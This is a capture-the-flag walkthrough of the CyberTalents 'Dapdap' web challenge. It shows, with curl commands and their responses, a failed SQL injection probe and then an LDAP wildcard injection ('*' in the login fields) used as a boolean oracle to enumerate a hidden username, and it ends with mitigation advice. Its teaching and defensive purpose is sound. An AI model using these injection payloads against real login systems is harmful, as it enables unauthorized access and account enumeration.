# CyberTalents — Dapdap

## Challenge Overview

- **Platform:** CyberTalents Labs
- **Challenge:** Dapdap
- **Category:** Web Security
- **Difficulty:** Medium
- **Objective:** Find a way past the application's login door and recover the challenge flag.
- **Target:** `http://cdcamxwl32pue3e6m5l3nq94bq36o5l3n1jwfqz6o-web.cybertalentslabs.com/`

> **Note:** The target above is the lab instance used during this investigation. Lab instances can change, so I keep the URL in one place in the enumeration script.

## 1. Initial Reconnaissance

I started by requesting the home page and saving its HTML for local inspection:

```bash
export TARGET='http://cdcamxwl32pue3e6m5l3nq94bq36o5l3n1jwfqz6o-web.cybertalentslabs.com'
mkdir -p ~/dapdap
cd ~/dapdap
curl -sS -D response-headers.txt "$TARGET/" -o index.html
```

The page returned **HTTP 200 OK**. The response identified the web server as `nginx/1.27.1`, and the HTML page title was `Identifier`.

I inspected the page source:

```bash
grep -nE 'form|user_id|password|login|admin|secret' index.html
```

The page contained a login form that submitted a `POST` request to `/` with these fields:

```html
<form action="/" method="POST">
  <input type="text" name="user_id" />
  <input type="password" name="password" />
  <input type="hidden" name="login" value="1" />
</form>
```

A comment near the end of the HTML was especially interesting. It said that the administrator's username had been changed to something secret and difficult to guess. I treated this as the main challenge clue: the username itself was likely important.

## 2. Checking Common Web Paths

I checked a small set of common page names to see whether the application exposed a separate login, admin, user, or API endpoint:

```bash
for path in admin admin.php login.php index.php users.php directory.php api.php; do
    printf '%-16s ' "$path"
    curl -sS -o /tmp/dapdap-response \
      -w '%{http_code} %{size_download}\n' "$TARGET/$path"
done
```

The paths `/admin`, `/admin.php`, `/login.php`, `/users.php`, `/directory.php`, and `/api.php` returned **404 Not Found**. `/index.php` returned the same `Identifier` page as `/`.

This suggested that the login logic was handled by the root page rather than by a separate login endpoint.

## 3. Understanding the Login Response

I first established a session and tested the visible guest credentials:

```bash
curl -sS -c cookies.txt "$TARGET/" -o /dev/null

curl -sS -b cookies.txt -c cookies.txt \
  -X POST "$TARGET/" \
  --data-urlencode 'user_id=guest' \
  --data-urlencode 'password=guest' \
  -d 'login=1' \
  -o guest-login.html

grep -oE 'Welcome [^<]+' guest-login.html
```

The response contained:

```text
Welcome guest
```

I then sent an invalid username and password:

```bash
curl -sS -c invalid-cookies.txt "$TARGET/" -o /dev/null

curl -sS -b invalid-cookies.txt \
  -X POST "$TARGET/" \
  --data-urlencode 'user_id=invaliduser' \
  --data-urlencode 'password=wrong' \
  -d 'login=1' \
  -o invalid-login.html

grep -oE 'Welcome [^<]+|Credentials are wrong!' invalid-login.html
```

The response contained:

```text
Credentials are wrong!
```

These tests established a useful response difference: successful authentication produced a `Welcome ...` message, while rejected credentials produced `Credentials are wrong!`.

## 4. A SQL Injection Check

Because the login form accepted user-controlled fields, I briefly checked whether a basic SQL injection string changed the result:

```bash
curl -sS -b invalid-cookies.txt \
  -X POST "$TARGET/" \
  --data-urlencode "user_id=' OR '1'='1' -- -" \
  --data-urlencode 'password=wrong' \
  -d 'login=1' \
  -o sql-test.html

grep -oE 'Welcome [^<]+|Credentials are wrong!' sql-test.html
```

The application returned `Credentials are wrong!`. The response was a normal HTML page, with no visible SQL or PHP error. This particular SQL-style payload did not bypass the login, so I did not treat SQL injection as the solution.

## 5. Identifying LDAP Wildcard Behavior

The challenge's username hint made it important to test how the application handled special characters. I submitted an asterisk in both form fields, using a fresh session:

```bash
curl -sS -c ldap-cookies.txt "$TARGET/" -o /dev/null

curl -sS -b ldap-cookies.txt \
  -X POST "$TARGET/" \
  --data-urlencode 'user_id=*' \
  --data-urlencode 'password=*' \
  -d 'login=1' \
  -o wildcard-test.html

grep -oE 'Welcome [^<]+|Credentials are wrong!' wildcard-test.html
```

The response was:

```text
Welcome *
```

This was the important behavior. The asterisk was being treated as a wildcard by the authentication check, consistent with an LDAP filter rather than a normal literal username comparison.

I could now use the login response as a **boolean oracle**:

- A `Welcome ...` response meant the supplied username pattern matched.
- `Credentials are wrong!` meant that pattern did not match with the wildcard password.

The wildcard password was important. Earlier tests that used a wrong literal password could not tell me whether a username existed, because the password check could still fail.

## 6. Testing Username Prefixes

I tested several candidate prefixes with `password=*`. The first batch included `admin*`, `g*`, `gu*`, `gue*`, and `guest*`.

The shell initially expanded unquoted patterns such as `a*` and `g*` into local filenames. I corrected this by disabling pathname expansion with `set -f` and placing each pattern in quotes:

```bash
set -f

for prefix in 'a*' 'ad*' 'adm*' 'admin*' 'g*' 'gu*' 'gue*' 'guest*'; do
    printf '%-10s ' "$prefix"

    curl -sS -b ldap-cookies.txt \
      -X POST "$TARGET/" \
      --data-urlencode "user_id=$prefix" \
      --data-urlencode 'password=*' \
      -d 'login=1' |
      grep -oE 'Welcome [^<]+|Credentials are wrong!'
done

set +f
```

The `g*`, `gu*`, `gue*`, and `guest*` patterns matched the known guest account. The `admin*` pattern did not match. This prevented me from mistaking the known guest account for the administrator.

I then tested the first character across lowercase letters, uppercase letters, and digits. The positive results included `g*`, `m*`, and `x*` (and their uppercase equivalents). Since `g*` was already explained by the guest account, I investigated the `x*` branch.

The next prefix tests narrowed the branch as follows:

```text
x*    -> match
xx*   -> match
xxx*  -> match
xxxf* -> match
```

At this point, continuing manually one character at a time would be repetitive. I automated the prefix checks.

## 7. Automating Prefix Enumeration

I used a separate Python script so that the enumeration logic would not be mixed into the write-up. The script is provided as [`ldap_enum.py`](ldap_enum.py).

The script:

1. Starts from a prefix already found during manual testing.
2. Tries each character in a defined candidate character set.
3. Sends `user_id=<prefix>*` and `password=*` to the login form.
4. Treats the `Welcome ...` response as a positive match.
5. Recursively explores every matching extension.
6. Checks whether a prefix is also a complete username.
7. Stops exploring a branch when no additional character matches, with a maximum-length limit as a safeguard.

### Requirements

I used Python 3 and the `requests` package. On Kali or another Debian-based system, I can install the package with:

```bash
sudo apt update
sudo apt install python3-requests
```

### Running the script

Save `ldap_enum.py` in the same directory as this Markdown file, review the `TARGET` value at the top, then run:

```bash
python3 ldap_enum.py
```

During this investigation I started the automated search from the previously confirmed prefix `xxxf`. The script found further matching extensions and eventually identified a complete username candidate. The exact value is intentionally hidden in the spoiler section below.

### Important implementation detail

The script uses `requests` to send form data, so characters such as `{`, `}`, `*`, and `#` are URL-encoded correctly. This avoids shell wildcard expansion and reduces mistakes when testing special characters.

## 8. Extracting the Flag

The recovered username contained a flag-shaped string surrounded by extra characters. I separated the flag-shaped portion from the surrounding username padding.

I then performed a final check by submitting the complete recovered username with `password=*`. The response was a `Welcome ...` message containing the full submitted username. This confirmed that the complete candidate matched the application's authentication filter.

> The lab's acceptance of the extracted flag should be checked on the CyberTalents challenge page. A successful `Welcome ...` response confirms the matching username candidate; it does not, by itself, prove that the platform has accepted the extracted flag.

<details>
<summary><strong>Spoiler — recovered username (click to reveal)</strong></summary>

```text
xxxflag{xxxxxx_xxxxxxxxx_xxxx}xxx
```

</details>

<details>
<summary><strong>Spoiler — extracted flag (click to reveal)</strong></summary>

```text
flag{xxxxxx_xxxxxxxxx_xxxx}
```

</details>

## 9. What I Learned

- **Read the source code and comments.** The HTML comment pointed directly toward the administrator's username and gave a useful direction for the investigation.
- **Understand the application's response behavior.** A clear difference between successful and failed login messages can provide a useful true/false signal.
- **LDAP uses wildcard matching.** In an LDAP filter, `*` can match arbitrary characters. If user input is inserted into an LDAP filter without proper escaping, it may allow an attacker to test username patterns.
- **A wildcard password can isolate the username test.** A wrong literal password would make the result ambiguous. Using the observed wildcard behavior for the password allowed the username prefix to be tested separately.
- **Quote shell patterns.** Bash may expand `*` before a command receives it. Quoting the value or disabling pathname expansion prevents local filenames from replacing the intended test pattern.
- **Automate repetitive enumeration carefully.** A bounded recursive script is easier to manage than manually testing every character, and it can explore multiple matching branches.

## 10. Mitigation

To prevent this type of issue in a real application:

- Escape or safely parameterize user-controlled values before placing them into LDAP filters.
- Do not concatenate raw form input into LDAP filter strings.
- Use a well-tested LDAP library and its filter-escaping functions.
- Avoid exposing authentication details through distinguishable response messages where they are not needed.
- Apply rate limits and monitoring to repeated authentication attempts.

## Conclusion

The intended path was to inspect the page source, notice the unusual-username clue, test the login behavior, identify LDAP wildcard matching, and automate username-prefix enumeration. The discovered username contained the challenge's flag-shaped value, which I extracted and then checked against the challenge platform.

---

**Files in this write-up:**

- `Dapdap.md` — walkthrough, command history, observations, and analysis.
- `ldap_enum.py` — standalone prefix-enumeration script.
